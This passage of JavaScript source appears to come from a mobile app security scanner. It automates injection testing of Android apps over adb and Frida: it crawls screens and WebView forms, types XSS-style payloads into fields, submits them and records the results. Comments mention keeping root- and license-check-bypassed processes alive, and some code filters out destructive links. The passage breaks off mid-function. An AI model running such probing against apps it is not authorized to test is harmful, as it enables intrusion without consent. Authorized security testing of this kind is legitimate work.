const UI_NAV_HINT = /search|find|login|log in|sign.?in|account|profile|settings|menu|more|tools|browse|import|open|home|news|events|resources|benefits|membership|about|contact|help|support|directory|guide|card|post|service|officer|state|chapter|my.?vfw|tab|drawer/i;

function uiNodeKey(node, screenSignature = "") {
  return `${screenSignature}|${node.resourceId || ""}|${node.text || ""}|${node.contentDesc || ""}|${node.bounds?.x1 ?? ""},${node.bounds?.y1 ?? ""}`;
}

function uiNavigationCandidates(nodes, packageName) {
  const candidates = [];
  for (const node of Array.isArray(nodes) ? nodes : []) {
    if (!node.clickable || node.enabled === false || node.password) continue;
    if (isEditableUiNode(node) || node.checkable) continue;
    const owner = nodePackage(node);
    if (owner && owner !== packageName) continue;
    const label = uiNodeLabel(node).replace(/\s+/g, " ").trim();
    if (!label || label.length > 100) continue;
    if (UI_NAV_DESTRUCTIVE.test(label)) continue;
    if (/^(?:back|navigate up|close|dismiss|skip|allow|while using the app|only this time|don.t allow)$/i.test(label)) continue;
    const hinted = UI_NAV_HINT.test(`${label} ${node.resourceId || ""}`);
    const looksLikeControl = /Button|ImageButton|Tab|MenuItem|Drawer|Chip|Card/i.test(String(node.className || "")) || node.clickable;
    if (!hinted && !looksLikeControl) continue;
    if (!hinted && /^(?:search|find|go|submit|send|ok|done|next|continue|done)$/i.test(label)) continue;
    const score = (hinted ? 0 : 100) + (/login|sign.?in|menu|account|profile|search|find/i.test(label) ? 0 : 10);
    candidates.push({ node, label, score });
  }
  return candidates.sort((a, b) => a.score - b.score || (a.node.bounds?.y1 || 0) - (b.node.bounds?.y1 || 0));
}

async function uiScreenCatalog(xml, packageName, activity = null) {
  const nodes = uiNodes(xml || "");
  const fields = appInputFields(nodes, packageName, 20, { includePassword: true }).map((field) => ({
    label: fieldLabelForNode(field, nodes) || null,
    text: field.text || null,
    contentDesc: field.contentDesc || null,
    resourceId: field.resourceId || null,
    className: field.className || null,
    password: Boolean(field.password),
    bounds: field.bounds,
  }));
  const controls = nodes
    .filter((node) => node.clickable && !isEditableUiNode(node) && (!nodePackage(node) || nodePackage(node) === packageName))
    .filter((node) => Boolean(node.text || node.contentDesc || node.resourceId))
    .slice(0, 50)
    .map((node) => ({
      label: uiNodeLabel(node).slice(0, 100),
      resourceId: node.resourceId || null,
      className: node.className || null,
      bounds: node.bounds,
    }));
  const headings = nodes
    .filter((node) => Boolean(node.text || node.contentDesc) && !isEditableUiNode(node))
    .map((node) => String(node.text || node.contentDesc || "").replace(/\s+/g, " ").trim())
    .filter(Boolean)
    .slice(0, 12);
  const signature = crypto.createHash("sha1")
    .update(JSON.stringify([activity || "", fields.map((f) => `${f.label}|${f.resourceId}|${f.password}`), controls.map((c) => c.label).slice(0, 30), headings.slice(0, 8)]))
    .digest("hex")
    .slice(0, 14);
  return { xml, nodes, fields, controls, headings, signature, activity, title: headings[0] || null };
}

async function runInjectionUi(module, packageName, launcherActivity) {
  const payloads = Array.isArray(module.ui_payloads) ? module.ui_payloads.slice(0, 120) : [];
  const fieldLimit = Math.min(8, Math.max(1, Number(module.ui_field_limit) || 2));
  const commands = [];
  const observations = [];
  const pushCommand = (command) => {
    commands.push(command);
    recordSuiteProgress(command);
  };
  const pushObservation = (observation) => {
    observations.push(observation);
    const progress = state.suiteProgress;
    if (progress && progress.reviewId === state.suiteReviewId) {
      if (!Array.isArray(progress.observations)) progress.observations = [];
      progress.observations.push(sealObservationSecrets({ ...observation }, state.suiteEnvelopeKey));
    }
  };
  if (!payloads.length) return { fields: 0, commands, observations };
  // Deep UI/WebView exploration is opt-in. Without it, keep injection probes
  // to fields already visible on the initial screen: no screen crawling, no
  // WebView DOM probing, and no automatic route/link navigation.
  const deepUiDiscovery = module?.deep_ui_discovery === true;
  const stickyBeforeUi = state.fridaSticky?.package === packageName ? state.fridaSticky : null;
  const stickyPidBeforeUi = stickyBeforeUi ? await currentPackagePid(packageName) : "";
  const preserveStickyProcess = Boolean(stickyBeforeUi && stickyPidBeforeUi && String(stickyBeforeUi.pid) === String(stickyPidBeforeUi));
  // Keep the PairIP/root-bypassed process alive when an instrumented sticky
  // session exists; force-stopping it would rerun startup license checks
  // without the startup hooks. Relaunching the activity is sufficient.
  const stopResult = preserveStickyProcess
    ? { code: 0, stdout: "", stderr: "" }
    : await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
  await sleep(700);
  const launch = await launchApp(packageName, launcherActivity).catch(() => null);
  await sleep(4000);
  pushCommand({
    id: "injection:ui:launch",
    label: "Launch app for UI input tests",
    argv: launchArgv(packageName, launcherActivity),
    exit_code: launch?.code ?? stopResult?.code ?? null,
    stdout: truncate(launch?.stdout || stopResult?.stdout || ""),
    stderr: truncate(launch?.stderr || stopResult?.stderr || ""),
    phase: "prepare",
  });
  const assetCatalog = module?.static_hints?.asset_catalog || null;
  if (deepUiDiscovery && assetCatalog && (
    (assetCatalog.routes || []).length
    || (assetCatalog.fields || []).length
    || (assetCatalog.links || []).length
    || (assetCatalog.endpoints || []).length
  )) {
    pushObservation({
      type: "ui.asset_catalog",
      source: "packaged_web_assets",
      routes: (assetCatalog.routes || []).slice(0, 40),
      fields: (assetCatalog.fields || []).slice(0, 30),
      links: (assetCatalog.links || []).slice(0, 30),
      forms: (assetCatalog.forms || []).slice(0, 15),
      endpoints: (assetCatalog.endpoints || []).slice(0, 25),
    });
  }
  const wantsWebViewCatalog = deepUiDiscovery && module?.webview_surface !== false;
  const initialDom = wantsWebViewCatalog
    ? await collectWebViewDomCatalog(packageName).catch((error) => ({
      catalogs: [],
      observations: [],
      error: String(error?.message || error),
    }))
    : { catalogs: [], observations: [], error: null };
  const domCatalogs = Array.isArray(initialDom.catalogs) ? initialDom.catalogs : [];
  for (const catalog of domCatalogs) pushObservation(compactDomCatalog(catalog));
  if (domCatalogs.length || initialDom.error) {
    pushObservation({
      type: "ui.webview_discovery",
      catalogs: domCatalogs.length,
      fields: domCatalogs.reduce((total, catalog) => total + (Array.isArray(catalog.fields) ? catalog.fields.length : 0), 0),
      links: domCatalogs.reduce((total, catalog) => total + (Array.isArray(catalog.links) ? catalog.links.length : 0), 0),
      routes: domCatalogs.map((catalog) => catalog.route).filter(Boolean).slice(0, 8),
      reason: domCatalogs.length ? null : (initialDom.error || null),
    });
  }
  let xml = await dumpUi();
  let nodes = uiNodes(xml || "");
  const findFields = (list) => appEditFields(list, packageName, fieldLimit);
  let fields = findFields(nodes);
  const catalogScreens = [];
  const recordUiScreen = async (screenXml, screenNodes) => {
    const activity = await topActivityName().catch(() => null);
    const snapshot = await uiScreenCatalog(screenXml || "", packageName, activity);
    if (!catalogScreens.some((item) => item.signature === snapshot.signature)) {
      catalogScreens.push(snapshot);
      pushObservation({
        type: "ui.screen",
        signature: snapshot.signature,
        activity: snapshot.activity,
        title: snapshot.title,
        headings: snapshot.headings.slice(0, 8),
        fields: snapshot.fields.slice(0, 20).map((field) => ({
          label: field.label,
          type: field.password ? "password" : "text",
          resourceId: field.resourceId,
          className: field.className,
        })),
        controls: snapshot.controls.slice(0, 25).map((control) => control.label),
      });
    }
    return snapshot;
  };
  for (let attempt = 0; attempt < 2; attempt += 1) {
    const anr = nodes.find((node) => /isn't responding|is not responding|not responding/i.test(`${node.text} ${node.contentDesc}`));
    if (!anr) break;
    const wait = nodes.find((node) => node.clickable && /^wait$/i.test(node.text || ""));
    const close = nodes.find((node) => node.clickable && /^close app$/i.test(node.text || ""));
    const choice = wait || close;
    if (!choice) break;
    const x = Math.round((choice.bounds.x1 + choice.bounds.x2) / 2);
    const y = Math.round((choice.bounds.y1 + choice.bounds.y2) / 2);
    const tap = await adb(["shell", "input", "tap", String(x), String(y)], { timeoutMs: 15000 }).catch(() => null);
    pushCommand({
      id: `injection:ui:anr:${attempt}`,
      label: `Dismiss ANR dialog: ${anr.text || anr.contentDesc || "system dialog"}`,
      argv: ["shell", "input", "tap", String(x), String(y)],
      exit_code: tap?.code ?? null,
      stdout: truncate(tap?.stdout || ""),
      stderr: truncate(tap?.stderr || ""),
      phase: "prepare",
    });
    await sleep(1200);
    xml = await dumpUi();
    nodes = uiNodes(xml || "");
    fields = findFields(nodes);
  }
  let currentSnapshot = await recordUiScreen(xml, nodes);
  const startScreenSignature = currentSnapshot.signature;
  const screenPaths = new Map([[startScreenSignature, []]]);
  const triedNavigation = new Set();
  let navigationAttempts = 0;
  let backPresses = 0;
  const navigationBudget = Math.min(6, Math.max(2, Number(module.ui_navigation_attempts) || 5));
  const navigationDeadline = Date.now() + 35000;
  while (deepUiDiscovery && !fields.length && navigationAttempts < navigationBudget && Date.now() < navigationDeadline) {
    const previousSnapshot = currentSnapshot;
    const candidates = uiNavigationCandidates(nodes, packageName)
      .filter(({ node }) => !triedNavigation.has(uiNodeKey(node, previousSnapshot.signature)));
    const candidate = candidates[0];
    if (!candidate) {
      if (previousSnapshot.signature !== startScreenSignature && backPresses < 2) {
        backPresses += 1;
        await adb(["shell", "input", "keyevent", "4"], { timeoutMs: 10000 }).catch(() => null);
        await sleep(900);
        xml = await dumpUi();
        nodes = uiNodes(xml || "");
        fields = findFields(nodes);
        currentSnapshot = await recordUiScreen(xml, nodes);
        if (!screenPaths.has(currentSnapshot.signature)) screenPaths.set(currentSnapshot.signature, []);
        navigationAttempts += 1;
        continue;
      }
      break;
    }
    const opener = candidate.node;
    triedNavigation.add(uiNodeKey(opener, previousSnapshot.signature));
    const descriptor = {
      label: candidate.label || uiNodeLabel(opener),
      resourceId: opener.resourceId || "",
      className: opener.className || "",
    };
    const x = Math.round((opener.bounds.x1 + opener.bounds.x2) / 2);
    const y = Math.round((opener.bounds.y1 + opener.bounds.y2) / 2);
    const tap = await adb(["shell", "input", "tap", String(x), String(y)], { timeoutMs: 15000 }).catch(() => null);
    pushCommand({
      id: `injection:ui:navigate:${navigationAttempts}`,
      label: `Open UI surface: ${candidate.label || "candidate"}`,
      argv: ["shell", "input", "tap", String(x), String(y)],
      exit_code: tap?.code ?? null,
      stdout: truncate(tap?.stdout || ""),
      stderr: truncate(tap?.stderr || ""),
      phase: "prepare",
    });
    await sleep(1600);
    xml = await dumpUi();
    nodes = uiNodes(xml || "");
    fields = findFields(nodes);
    currentSnapshot = await recordUiScreen(xml, nodes);
    if (currentSnapshot.signature !== previousSnapshot.signature) {
      const parentPath = screenPaths.get(previousSnapshot.signature) || [];
      if (!screenPaths.has(currentSnapshot.signature)) {
        screenPaths.set(currentSnapshot.signature, [...parentPath, descriptor]);
      }
      backPresses = 0;
    }
    navigationAttempts += 1;
  }
  const activeScreenPath = screenPaths.get(currentSnapshot.signature) || [];
  const replayUiPath = async (pathSteps) => {
    let replayXml = await dumpUi();
    let replayNodes = uiNodes(replayXml || "");
    let replayFields = findFields(replayNodes);
    for (let stepIndex = 0; stepIndex < pathSteps.length && !replayFields.length; stepIndex += 1) {
      const step = pathSteps[stepIndex];
      const match = replayNodes.find((node) => (
        node.clickable
        && (!nodePackage(node) || nodePackage(node) === packageName)
        && !isEditableUiNode(node)
        && (
          (step.resourceId && node.resourceId === step.resourceId)
          || (step.label && uiNodeLabel(node).replace(/\s+/g, " ").trim() === step.label)
          || (step.label && uiNodeLabel(node).replace(/\s+/g, " ").trim().includes(step.label))
        )
      ));
      if (!match) break;
      await tapUiNode(match).catch(() => null);
      await sleep(1500);
      replayXml = await dumpUi();
      replayNodes = uiNodes(replayXml || "");
      replayFields = findFields(replayNodes);
    }
    return { xml: replayXml, nodes: replayNodes, fields: replayFields };
  };
  pushCommand({
    id: "injection:ui:fields",
    label: "Inspect visible input fields",
    argv: ["shell", "uiautomator", "dump", "--compressed", "/sdcard/window_dump.xml"],
    exit_code: xml ? 0 : 1,
    stdout: JSON.stringify({
      nodes: nodes.length,
      clickable: nodes.filter((node) => node.clickable).length,
      fields: fields.length,
      field_labels: fields.map((field) => fieldLabelForNode(field, nodes) || field.resourceId || "input"),
    }),
    stderr: "",
    phase: "observe",
  });
  if (!fields.length) {
    if (!deepUiDiscovery) {
      pushObservation({
        type: "ui.discovery",
        signal: false,
        reason: "No editable fields were found on the initial screen. Deep UI/WebView discovery is disabled; set deep_ui_discovery for an explicitly approved test app to crawl additional screens, WebView DOM, internal links, and packaged routes.",
        nodes: nodes.length,
        navigation_attempts: 0,
        screens: catalogScreens.length,
        deep_ui_discovery: false,
      });
      return { fields: 0, commands, observations };
    }
    // A hybrid/WebView screen can present inputs that uiautomator exposes
    // only as generic views. Follow safe links from the WebView DOM catalog
    // and probe inputs through the DOM when native fields are unavailable.
    if (navigationAttempts > 0 && wantsWebViewCatalog) {
      const refreshedDom = await collectWebViewDomCatalog(packageName).catch(() => null);
      for (const catalog of Array.isArray(refreshedDom?.catalogs) ? refreshedDom.catalogs : []) {
        domCatalogs.push(catalog);
        pushObservation({ ...compactDomCatalog(catalog), refreshed_after_navigation: true });
      }
    }
    let domCatalog = [...domCatalogs].reverse().find((catalog) => (catalog.fields || []).some((field) => (
      field.kind === "text" && !field.disabled && !field.readonly && field.type !== "password" && !field.frame
    ))) || [...domCatalogs].reverse().find((catalog) => (catalog.fields || []).some((field) => !field.frame)) || null;
    const domLinkHistory = [];
    if (!domCatalog?.fields?.some((field) => field.kind === "text")) {
      for (const catalog of domCatalogs.slice(-2)) {
        const route = String(catalog.route || "");
        const safeLinks = (Array.isArray(catalog.links) ? catalog.links : [])
          .filter((item) => item && !item.external && item.href_path && item.href_path !== route)
          .filter((item) => !/logout|log out|sign out|delete|remove|reset|pay|purchase|buy|checkout|donate|subscribe|unsubscribe|account\/delete|settings|privacy|terms|help|support/i.test(`${item.text || ""} ${item.href_path}`))
          .slice(0, 2);
        for (const link of safeLinks) {
          if (state.suiteCancel === state.suiteReviewId) break;
          const clickJob = {
            id: `nav-${Date.now().toString(36)}-${domLinkHistory.length}`,
            action: "click",
            href: link.href_path,
            text: link.text || link.aria_label || null,
          };
          const clicked = await runWebViewDomProbe(packageName, clickJob, { timeoutSeconds: 4 }).catch(() => null);
          await sleep(1200);
          const nextCatalog = await collectWebViewDomCatalog(packageName).catch(() => null);
          const next = nextCatalog?.catalogs?.[0] || null;
          if (next) {
            domCatalogs.push(next);
            pushObservation({
              ...compactDomCatalog(next),
              navigated_from: route,
              via: link.text || link.aria_label || link.href_path,
            });
          }
          domLinkHistory.push({ via: link.text || link.href_path, clicked: Boolean(clicked?.ok), route: next?.route || null });
          if (next && (next.fields || []).some((field) => field.kind === "text" && !field.disabled && !field.readonly && field.type !== "password" && !field.frame)) {
            domCatalog = next;
            break;
          }
          if (clicked?.ok) {
            await runWebViewDomProbe(packageName, { id: `back-${Date.now().toString(36)}`, action: "back" }, { timeoutSeconds: 4 }).catch(() => null);
            await sleep(700);
          }
        }
        if (domCatalog?.fields?.some((field) => field.kind === "text" && !field.disabled && !field.readonly && field.type !== "password" && !field.frame)) break;
      }
    }
    if (!domCatalog?.fields?.some((field) => field.kind === "text" && !field.disabled && !field.readonly && field.type !== "password" && !field.frame)) {
      const safeRoutes = (Array.isArray(assetCatalog?.routes) ? assetCatalog.routes : [])
        .filter((route) => route && !/[:*]/.test(route))
        .filter((route) => /^(?:login|log-in|signin|sign-in|auth\/login|account|profile|search|find|home|tabs)/i.test(route))
        .filter((route) => !/^(?:auth-callback|logout|signout|delete|reset|register|settings)/i.test(route))
        .slice(0, 2);
      for (const route of safeRoutes) {
        if (state.suiteCancel === state.suiteReviewId) break;
        const path = `/${String(route).replace(/^\/+/, "")}`;
        const currentRoute = String(domCatalog?.route || "");
        if (currentRoute === path) continue;
        const routeJob = { id: `route-${Date.now().toString(36)}`, action: "route", path };
        const navigated = await runWebViewDomProbe(packageName, routeJob, { timeoutSeconds: 4 }).catch(() => null);
        await sleep(1200);
        const nextCatalog = await collectWebViewDomCatalog(packageName).catch(() => null);
        const next = nextCatalog?.catalogs?.[0] || null;
        if (next) {
          domCatalogs.push(next);
          pushObservation({
            ...compactDomCatalog(next),
            navigated_from_route: currentRoute || null,
            via_static_route: path,
          });
        }
        domLinkHistory.push({ via: path, route: next?.route || null, source: "packaged_route", clicked: Boolean(navigated?.ok) });
        if (next && (next.fields || []).some((field) => field.kind === "text" && !field.disabled && !field.readonly && field.type !== "password" && !field.frame)) {
          domCatalog = next;
          break;
        }
        if (navigated?.ok) {
          await runWebViewDomProbe(packageName, { id: `back-route-${Date.now().toString(36)}`, action: "back" }, { timeoutSeconds: 4 }).catch(() => null);
          await sleep(700);
        }
      }
    }
    const domFields = (domCatalog?.fields || []).filter((field) => (
      field.kind === "text" && !field.disabled && !field.readonly && field.type !== "password" && !field.frame
    )).slice(0, Math.min(2, fieldLimit));
    if (domFields.length) {
      pushObservation({
        type: "ui.discovery",
        signal: true,
        source: "webview_dom",
        reason: `Native accessibility exposed no editable fields; the WebView DOM catalog found ${domFields.length} text input(s) on ${domCatalog?.route || "the current route"}.`,
        fields: domFields.map((field) => field.label || field.placeholder || field.name || field.id || "input"),
        links_followed: domLinkHistory,
      });
      let domFieldsProbed = 0;
      for (let fieldIndex = 0; fieldIndex < domFields.length; fieldIndex += 1) {
        const field = domFields[fieldIndex];
        const fieldLabel = field.label || field.placeholder || field.name || field.id || `WebView field ${fieldIndex + 1}`;
        const pseudoField = {
          text: fieldLabel,
          contentDesc: field.placeholder || "",
          resourceId: field.name || field.id || "",
          label: fieldLabel,
        };
        const fieldPayloads = uiPayloadsForField(pseudoField, payloads).slice(0, 8);
        let attempted = false;
        for (const payload of fieldPayloads) {
          if (state.suiteCancel === state.suiteReviewId) break;
          attempted = true;
          const jobId = `webview:${fieldIndex}:${payload.id}:${Date.now().toString(36)}`;
          const waitMs = Math.min(4000, Math.max(1000, Number(module.ui_wait_ms) || 2000));
          const timeoutSeconds = Math.max(4, Math.ceil((waitMs + 1000) / 1000) + 2);
          const runResult = await runWebViewDomProbe(packageName, {
            id: jobId,
            action: "probe",
            field: {
              dom_index: field.dom_index,
              name: field.name || null,
              id: field.id || null,
              placeholder: field.placeholder || null,
              label: field.label || null,
            },
            payload: { id: payload.id, value: payload.value },
            wait_ms: waitMs,
          }, { timeoutSeconds }).catch(() => null);
          const probe = runResult?.probe || null;
          const after = runResult?.after || null;
          const ok = Boolean(runResult?.ok && probe?.ok);
          const output = [probe?.text || "", after?.text || ""].filter(Boolean).join("\n");
          const typeOutput = ok
            ? `filled WebView field ${field.name || field.id || fieldLabel} (${probe?.field?.type || "text"})`
            : `WebView DOM probe did not complete: ${runResult?.reason || runResult?.error || probe?.reason || "unknown error"}`;
          const submitOutput = ok
            ? `submitted=${Boolean(probe?.submitted)} submit=${probe?.submit_label || "none"}`
            : "";
          pushCommand({
            id: `injection:webview:${fieldIndex}:${payload.id}:type`,
            label: `Fill WebView ${payload.label} into ${fieldLabel}`,
            argv: runResult?.argv || ["frida", "-U", "-p", "<pid>", "-l", "ui_probe.js"],
            exit_code: ok ? 0 : 1,
            stdout: truncate(typeOutput),
            stderr: truncate(probe?.reason || runResult?.reason || runResult?.error || ""),
            injection: payload.id,
            probe_id: `webview:${fieldIndex}`,
            ui_field: fieldLabel,
            phase: "payload",
          });
          pushCommand({
            id: `injection:webview:${fieldIndex}:${payload.id}:submit`,
            label: `Submit ${payload.label} in WebView`,
            argv: ["frida", "-U", "-p", "<pid>", "-l", "ui_probe.js"],
            exit_code: ok ? 0 : 1,
            stdout: truncate(submitOutput),
            stderr: "",
            injection: payload.id,
            probe_id: `webview:${fieldIndex}`,
            ui_field: fieldLabel,
            phase: "payload",
          });
          pushCommand({
            id: `injection:webview:${fieldIndex}:${payload.id}:observe`,
            label: `Read WebView DOM after ${payload.label}`,
            argv: ["frida", "-U", "-p", "<pid>", "-l", "ui_probe.js"],
            exit_code: ok && after ? 0 : 1,
            stdout: truncate(output || (after ? "" : "No post-submit DOM capture was returned.")),
            stderr: "",
            injection: payload.id,
            probe_id: `webview:${fieldIndex}`,
            ui_field: fieldLabel,
            phase: "observe",
          });
          const observation = injectionObservation(payload, output);
          if (observation) {
            pushObservation({
              ...observation,
              source: "webview_dom",
              field: fieldLabel,
              payload: payload.value,
              submit_command: `WebView DOM submit (${probe?.submit_label || "form/enter"})`,
              observe_command: "WebView DOM innerText capture after submit",
              commands: [
                { id: `injection:webview:${fieldIndex}:${payload.id}:type`, label: "Fill WebView field", command: "WebView DOM set value + input/change events", stdout: truncate(typeOutput), stderr: "", exit_code: ok ? 0 : 1 },
                { id: `injection:webview:${fieldIndex}:${payload.id}:submit`, label: "Submit WebView form", command: "WebView DOM button click / form submit / Enter", stdout: truncate(submitOutput), stderr: "", exit_code: ok ? 0 : 1 },
                { id: `injection:webview:${fieldIndex}:${payload.id}:observe`, label: "Observe WebView DOM", command: "WebView DOM innerText capture", stdout: truncate(output), stderr: "", exit_code: ok && after ? 0 : 1 },
              ],
              reproduction: {
                field: fieldLabel,
                payload: payload.value,
                steps: [
                  `Open ${domCatalog?.route || "the WebView screen"} and locate the "${fieldLabel}" input.`,
                  `Fill the input with: ${payload.value}`,
                  `Submit the surrounding form or control (${probe?.submit_label || "form/enter"}).`,
                  "Read the WebView DOM text and compare it with the baseline.",
                ],
                expected: payload.id.startsWith("xss")
                  ? "The WebView DOM contains the HELIOSCAN_XSS marker."
                  : "The payload reaches the sink and produces the expected error, marker, or callback.",
              },
            });
          }
        }
        if (attempted) domFieldsProbed += 1;
      }
      if (domFieldsProbed) return { fields: domFieldsProbed, commands, observations };
    }
    pushObservation({
      type: "ui.discovery",
      signal: false,
      reason: `No visible editable fields were found after launching the app and trying ${navigationAttempts} UI navigation surface${navigationAttempts === 1 ? "" : "s"}; the WebView DOM catalog exposed ${domCatalogs.reduce((total, catalog) => total + (catalog.fields || []).length, 0)} field(s).`,
      nodes: nodes.length,
      navigation_attempts: navigationAttempts,
      screens: catalogScreens.length,
      links_followed: domLinkHistory,
    });
    return { fields: 0, commands, observations };
  }
  let nodesForSubmit = nodes;
  for (let fieldIndex = 0; fieldIndex < fields.length; fieldIndex += 1) {
    let field = fields[fieldIndex];
    let nativeFieldLabel = fieldLabelForNode(field, nodesForSubmit) || field.resourceId || `field ${fieldIndex + 1}`;
    const fieldPayloads = uiPayloadsForField({ ...field, label: nativeFieldLabel }, payloads);
    for (let payloadIndex = 0; payloadIndex < fieldPayloads.length; payloadIndex += 1) {
      const payload = fieldPayloads[payloadIndex];
      if (state.suiteCancel === state.suiteReviewId) break;
      if (payloadIndex > 0) {
        // Inputs may replace the activity (for example a WebView). Relaunch
        // and re-discover the field before the next payload. Do not force-stop
        // a sticky instrumented process that depends on startup hooks.
        const relaunch = preserveStickyProcess
          ? { code: 0, stdout: "", stderr: "" }
          : await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
        await sleep(500);
        const relaunched = await launchApp(packageName, launcherActivity).catch(() => null);
        await sleep(2500);
        let freshXml = await dumpUi();
        let freshNodes = uiNodes(freshXml || "");
        let freshFields = findFields(freshNodes);
        if (activeScreenPath.length && !freshFields[fieldIndex]) {
          const replayed = await replayUiPath(activeScreenPath);
          freshXml = replayed.xml;
          freshNodes = replayed.nodes;
          freshFields = replayed.fields;
        }
        pushCommand({
          id: `injection:ui:${fieldIndex}:${payload.id}:relaunch`,
          label: "Relaunch app and rediscover input field",
          argv: launchArgv(packageName, launcherActivity),
          exit_code: relaunched?.code ?? relaunch?.code ?? null,
          stdout: truncate(relaunched?.stdout || ""),
          stderr: truncate(relaunched?.stderr || relaunch?.stderr || ""),
          injection: payload.id,
          probe_id: `ui:${fieldIndex}`,
          phase: "prepare",
        });
        if (!freshFields[fieldIndex]) {
          pushObservation({
            type: "ui.discovery",
            signal: false,
            reason: `Input field ${fieldIndex + 1} disappeared after a payload; remaining UI payloads were not attempted.`,
            payload: payload.id,
          });
          break;
        }
        field = freshFields[fieldIndex];
        nodesForSubmit = freshNodes;
        nativeFieldLabel = fieldLabelForNode(field, nodesForSubmit) || field.resourceId || `field ${fieldIndex + 1}`;
      }
      if (numberOnlyField(field) && !/^\d+$/.test(String(payload.value || ""))) continue;
      const initialSubmitNode = submitNodeForField(field, nodesForSubmit);
      const fieldLabel = nativeFieldLabel;
      const keyPlan = keyEventCommandsForText(payload.value);
      const typeShell = keyPlan.commands.join("; ");
      if (keyPlan.unsupported) {
        pushCommand({
          id: `injection:ui:${fieldIndex}:${payload.id}:type`,
          label: `Skip ${payload.label} into ${fieldLabel}`,
          argv: ["shell", "input", "keyevent <unsupported character>"],
          exit_code: 1,
          stdout: "",
          stderr: `UI payload contains a character that key events cannot type: ${JSON.stringify(keyPlan.unsupported)}`,
          injection: payload.id,
          probe_id: `ui:${fieldIndex}`,
          ui_field: fieldLabel,
          phase: "prepare",
          skipped: true,
        });
        continue;
      }
      await tapUiNode(field).catch(() => null);
      await sleep(200);
      await adb(["shell", "input", "keycombination", "113", "29"], { timeoutMs: 10000 }).catch(() => null);
      const typeResult = typeShell
        ? await adb(["shell", typeShell], {
          timeoutMs: Math.min(120000, Math.max(20000, keyPlan.commands.length * 1200 + 10000)),
        }).catch(() => null)
        : null;
      await sleep(300);
      // Re-dump after typing: the soft keyboard can resize or scroll the app,
      // so the submit button coordinates from before typing may be stale.
      const dumpAfterType = () => adb(
        ["shell", "uiautomator dump --compressed /sdcard/window_dump.xml >/dev/null; cat /sdcard/window_dump.xml"],
        { timeoutMs: 30000, maxOutput: 60000 },
      ).catch(() => null);
      let afterTypeXml = await dumpAfterType();
      // Hide the IME before submitting so the result view is inside the app
      // window again, and the submit coordinates from the fresh dump match.
      if (await hideSoftKeyboard(afterTypeXml?.stdout || "").catch(() => false)) {
        afterTypeXml = await dumpAfterType();
      }
      const afterTypeNodes = uiNodes(afterTypeXml?.stdout || "");
      const afterTypeFields = afterTypeNodes.length ? appEditFields(afterTypeNodes, packageName, fieldLimit) : [];
      const submitField = afterTypeFields[fieldIndex] || field;
      const submitNode = afterTypeNodes.length
        ? submitNodeForField(submitField, afterTypeNodes) || initialSubmitNode
        : initialSubmitNode;
      const submitX = submitNode ? Math.round((submitNode.bounds.x1 + submitNode.bounds.x2) / 2) : null;
      const submitY = submitNode ? Math.round((submitNode.bounds.y1 + submitNode.bounds.y2) / 2) : null;
      const submitCommand = submitNode
        ? `adb shell input tap ${submitX} ${submitY}`
        : "adb shell input keyevent 66";
      const submitResult = submitNode
        ? await tapUiNode(submitNode).catch(() => null)
        : await adb(["shell", "input", "keyevent", "66"], { timeoutMs: 15000 }).catch(() => null);
      await sleep(Math.max(500, Number(module.ui_wait_ms) || 1500));
      const observeResult = await adb(
        ["shell", "uiautomator dump --compressed /sdcard/window_dump.xml >/dev/null; cat /sdcard/window_dump.xml"],
        { timeoutMs: 30000, maxOutput: 60000 },
      ).catch(() => null);
      const output = `${typeResult?.stdout || ""}\n${typeResult?.stderr || ""}\n${observeResult?.stdout || ""}`;
      const visibleText = uiNodes(observeResult?.stdout || "")
        .map((node) => `${node.text || ""} ${node.contentDesc || ""}`.trim())
        .filter(Boolean)
        .join("\n");
      const typeCommand = typeShell ? `adb shell ${typeShell}` : "adb shell input keyevent";
      const typedFieldText = afterTypeFields[fieldIndex]?.text || "";
      const typeOutput = [typeResult?.stdout || "", typedFieldText ? `field_text=${typedFieldText}` : ""].filter(Boolean).join("\n");
      const observeCommand = "adb shell uiautomator dump --compressed /sdcard/window_dump.xml >/dev/null; cat /sdcard/window_dump.xml";
      const observeOutput = visibleText || observeResult?.stdout || "";
      pushCommand({
        id: `injection:ui:${fieldIndex}:${payload.id}:type`,
        label: `Type ${payload.label} into ${fieldLabel}`,
        argv: ["shell", typeShell || "input keyevent"],
        exit_code: typeResult?.code ?? null,
        stdout: truncate(typeOutput),
        stderr: truncate(typeResult?.stderr || ""),
        injection: payload.id,
        probe_id: `ui:${fieldIndex}`,
        ui_field: fieldLabel,
        phase: "payload",
      });
      pushCommand({
        id: `injection:ui:${fieldIndex}:${payload.id}:submit`,
        label: `Submit ${payload.label} input`,
        argv: submitNode ? ["shell", "input", "tap", String(submitX), String(submitY)] : ["shell", "input", "keyevent", "66"],
        exit_code: submitResult?.code ?? null,
        stdout: truncate(submitResult?.stdout || ""),
        stderr: truncate(submitResult?.stderr || ""),
        injection: payload.id,
        probe_id: `ui:${fieldIndex}`,
        ui_field: fieldLabel,
        phase: "payload",
      });
      pushCommand({
        id: `injection:ui:${fieldIndex}:${payload.id}:observe`,
        label: `Read app screen after ${payload.label}`,
        argv: ["shell", "uiautomator dump --compressed /sdcard/window_dump.xml >/dev/null; cat /sdcard/window_dump.xml"],
        exit_code: observeResult?.code ?? null,
        stdout: truncate(observeOutput),
        stderr: truncate(observeResult?.stderr || ""),
        injection: payload.id,
        probe_id: `ui:${fieldIndex}`,
        ui_field: fieldLabel,
        phase: "observe",
      });
      const observation = injectionObservation(payload, output);
      if (observation) {
        pushObservation({
          ...observation,
          field: fieldLabel,
          payload: payload.value,
          command: typeCommand,
          submit_command: submitCommand,
          observe_command: observeCommand,
          commands: [
            { id: `injection:ui:${fieldIndex}:${payload.id}:launch`, label: "Launch activity", command: launchCommandText(packageName, launcherActivity), stdout: "", stderr: "", exit_code: 0 },
            { id: `injection:ui:${fieldIndex}:${payload.id}:type`, label: "Type payload", command: typeCommand, stdout: truncate(typeOutput), stderr: truncate(typeResult?.stderr || ""), exit_code: typeResult?.code ?? null },
            { id: `injection:ui:${fieldIndex}:${payload.id}:submit`, label: "Submit", command: submitCommand, stdout: truncate(submitResult?.stdout || ""), stderr: truncate(submitResult?.stderr || ""), exit_code: submitResult?.code ?? null },
            { id: `injection:ui:${fieldIndex}:${payload.id}:observe`, label: "Observe", command: observeCommand, stdout: truncate(observeOutput), stderr: truncate(observeResult?.stderr || ""), exit_code: observeResult?.code ?? null },
          ],
          reproduction: {
            field: fieldLabel,
            payload: payload.value,
            steps: [
